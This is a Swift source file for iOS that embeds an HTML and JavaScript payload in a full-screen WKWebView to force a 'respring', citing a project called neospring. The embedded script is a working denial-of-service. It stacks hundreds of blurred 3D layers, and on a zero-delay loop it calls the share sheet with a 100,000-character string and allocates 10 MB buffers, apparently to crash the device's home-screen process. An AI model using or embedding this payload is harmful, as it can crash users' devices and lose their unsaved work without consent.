import UIKit
import WebKit

/// Userspace respring via WebKit payload (rooootdev/neospring; see iDevicePro Airlift docs).
enum NeoSpring {
    private static let payload = """
    <!DOCTYPE html>
    <html>
        <body>
            <iframe id="frame" srcdoc="" sandbox="allow-forms allow-modals allow-orientation-lock allow-pointer-lock allow-popups allow-presentation allow-scripts"></iframe>
            <script>
                const frame = document.getElementById('frame');
                const funfun = `
                    <html>
                    <body>
                        <script>
                            const container = document.createElement('div');
                            container.style.cssText = 'perspective: 1px; perspective-origin: 9999999% 9999999%;';
                            document.body.appendChild(container);

                            for (let i = 0; i < 500; i++) {
                                let d = document.createElement('div');
                                d.style.cssText = 'position: absolute; width: 100vw; height: 100vh; backdrop-filter: blur(100px); -webkit-backdrop-filter: blur(100px); transform: translate3d(100000px, 100000px, ' + i + 'px) rotateY(90deg);';
                                container.appendChild(d);
                            }

                            setInterval(() => {
                                navigator.share({ title: 'R', text: 'R'.repeat(100000) }).catch(() => {});
                                let x = new Uint8Array(1024 * 1024 * 10);
                                crypto.getRandomValues(x);
                            }, 0);
                        <\\/script>
                    </body>
                    </html>
                `;

                frame.srcdoc = funfun;
            </script>
        </body>
    </html>
    """

    private static var active: WKWebView?

    @MainActor
    static func trigger() -> Bool {
        guard let window = keyWindow() else { return false }
        guard active == nil else { return true }

        let configuration = WKWebViewConfiguration()
        configuration.defaultWebpagePreferences.allowsContentJavaScript = true
        let webView = WKWebView(frame: window.bounds, configuration: configuration)
        webView.isOpaque = true
        webView.backgroundColor = .black
        webView.autoresizingMask = [.flexibleWidth, .flexibleHeight]
        active = webView
        window.addSubview(webView)
        webView.loadHTMLString(payload, baseURL: nil)

        DispatchQueue.main.asyncAfter(deadline: .now() + 8) { release() }
        return true
    }

    @MainActor
    private static func release() {
        guard let webView = active else { return }
        active = nil
        webView.stopLoading()
        webView.removeFromSuperview()
    }

    @MainActor
    private static func keyWindow() -> UIWindow? {
        let scenes = UIApplication.shared.connectedScenes.compactMap { $0 as? UIWindowScene }
        for scene in scenes where scene.activationState == .foregroundActive {
            if let key = scene.windows.first(where: \.isKeyWindow) { return key }
            if let any = scene.windows.first { return any }
        }
        return nil
    }
}